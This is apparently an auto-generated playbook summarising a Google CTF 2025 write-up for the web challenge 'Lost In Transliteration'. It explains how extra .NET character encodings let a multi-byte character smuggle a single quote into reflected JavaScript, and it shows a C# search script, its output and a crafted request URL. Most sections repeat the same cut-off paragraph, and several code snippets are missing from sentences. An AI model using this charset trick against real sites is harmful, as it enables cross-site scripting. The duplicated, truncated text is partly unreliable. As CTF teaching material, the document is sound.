# Lost In Transliteration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5B18AE60F7C01260`
> Repository: google/google-ctf
> Original path: 2025/quals/web-lost-in-transliteration/README.md
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2025/quals/web-lost-in-transliteration/README.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2025
**Difficulty:** 

## Description

The challenge is written in C#. In the beginning of Program.cs we can find the following line: This statement enables a broader range of character encodings within the application. By default, modern .NET platforms support only a limited set of Unicode encodings (like UTF-8 or UTF-16) and ASCII. However, with this registration, the available encodings expand significantly, including even those that are not ASCII-compatible. Another feature of the challenge that should immediately catch attention is the /file endpoint. By default it's used to load JavaScript, for example with the following URL: The q parameter is reflected in the content inside a snippet of JavaScript, for example: Most chara

## Concept

The challenge is written in C#. In the beginning of Program.cs we can find the following line: This statement enables a broader range of character encodings within the application. By default, modern .NET platforms support only a limited set of Unicode encodings (like UTF-8 or UTF-16) and ASCII. However, with this registration, the available encodings expand significantly, including even those that are not ASCII-compatible. Another feature of the challenge that should immediately catch attention is the /file endpoint. By default it's used to load JavaScript, for example with the following URL: The q parameter is reflected in the content inside a snippet of JavaScript, for example: Most chara

## Objective

Reproduce the documented solution for Lost In Transliteration and recover the flag.

## Prerequisites

- The challenge is written in C#. In the beginning of Program.cs we can find the following line: This statement enables a broader range of character encodings within the application. By default, modern .NET platforms support only a limited set of Unicode encodings (like UTF-8 or UTF-16) and ASCII. However, with this registration, the available encodings expand significantly, including even those tha

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Intended solution
- Intended solution (command 2)
- Intended solution (command 3)

## Tools

file

## Phases

### exploitation: Intended solution

WARNING: Spoilers ahead The fact that the challenge loads additional charsets is an immediate hint that the challenge will have something to do with them. The endpoint /file?filename=script.js, which is originally loaded with ct=text/javascript can also be loaded as text/html. Because the content contains a tag as well as an end tag , it's still possible to inject JavaScript even when content is set to text/html. In the /file endpoint, the content from the q parameter is reflected in the followi

```javascript
window.q = 'value_of_q_reflected_here';
```

**Expected:** x-Chinese-CNS: U+4E0C (%E4%B8%8C) bytes: A1-27
x-Chinese-CNS: U+4F58 (%E4%BD%98) bytes: A3-27
x-Chinese-CNS: U+4FDC (%E4%BF%9C) bytes: A9-27
x-Chinese-CNS: U+51C8 (%E5%87%88) bytes: AE-27
x-Chinese-CNS: U+51D8 (%E5%87%98) bytes: C9-27
x-Chinese-CNS: U+554E (%E5%95%8E) bytes: B4-27
x-Chinese-CNS: U+55C2 (%E5%97%82) bytes: C2-27
x-Chinese-CNS: U+56DF (%E5%9B%9F) bytes: A2-27
[...]

### exploitation: Intended solution (command 2)

WARNING: Spoilers ahead The fact that the challenge loads additional charsets is an immediate hint that the challenge will have something to do with them. The endpoint /file?filename=script.js, which is originally loaded with ct=text/javascript can also be loaded as text/html. Because the content contains a tag as well as an end tag , it's still possible to inject JavaScript even when content is set to text/html. In the /file endpoint, the content from the q parameter is reflected in the followi

Documented artifact:
using System;
using System.Text;
using System.Linq;

public class Program
{
	public static void Main()
	{
		// Make sure all encodings are loaded.
		Encoding.RegisterProvider(CodePagesEncodingProvider.Instance);
		foreach (EncodingInfo ei in Encoding.GetEncodings().OrderBy(e => e.Name))
		{
			var e = ei.GetEncoding();
			var name = ei.Name;
			for (int i = 0x80; i < 0xFFFF; ++i)
			{
				if (char.IsSurrogate((char)i))
					continue;
				var c = char.ConvertFromUtf32(i);
				var bytes = e.GetBytes(c);
				if (bytes.Length < 2)
					continue;
				if (bytes.Contains((byte)0x27))
				{
					var url = Uri.EscapeDataString(c);
					Console.WriteLine($"{name}: U+{i:X4} ({url}) bytes: {BitConverter.ToString(bytes)}");
				}
			}
		}
	}
}

**Expected:** x-Chinese-CNS: U+4E0C (%E4%B8%8C) bytes: A1-27
x-Chinese-CNS: U+4F58 (%E4%BD%98) bytes: A3-27
x-Chinese-CNS: U+4FDC (%E4%BF%9C) bytes: A9-27
x-Chinese-CNS: U+51C8 (%E5%87%88) bytes: AE-27
x-Chinese-CNS: U+51D8 (%E5%87%98) bytes: C9-27
x-Chinese-CNS: U+554E (%E5%95%8E) bytes: B4-27
x-Chinese-CNS: U+55C2 (%E5%97%82) bytes: C2-27
x-Chinese-CNS: U+56DF (%E5%9B%9F) bytes: A2-27
[...]

### exploitation: Intended solution (command 3)

WARNING: Spoilers ahead The fact that the challenge loads additional charsets is an immediate hint that the challenge will have something to do with them. The endpoint /file?filename=script.js, which is originally loaded with ct=text/javascript can also be loaded as text/html. Because the content contains a tag as well as an end tag , it's still possible to inject JavaScript even when content is set to text/html. In the /file endpoint, the content from the q parameter is reflected in the followi

```bash
/file?filename=script.js&q=abc%E4%B8%8C&ct=text/javascript;charset=x-chinese-cns
```

**Expected:** x-Chinese-CNS: U+4E0C (%E4%B8%8C) bytes: A1-27
x-Chinese-CNS: U+4F58 (%E4%BD%98) bytes: A3-27
x-Chinese-CNS: U+4FDC (%E4%BF%9C) bytes: A9-27
x-Chinese-CNS: U+51C8 (%E5%87%88) bytes: AE-27
x-Chinese-CNS: U+51D8 (%E5%87%98) bytes: C9-27
x-Chinese-CNS: U+554E (%E5%95%8E) bytes: B4-27
x-Chinese-CNS: U+55C2 (%E5%97%82) bytes: C2-27
x-Chinese-CNS: U+56DF (%E5%9B%9F) bytes: A2-27
[...]

## Source

- Repository: `google/google-ctf`
- Path: `2025/quals/web-lost-in-transliteration/README.md`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2025/quals/web-lost-in-transliteration/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
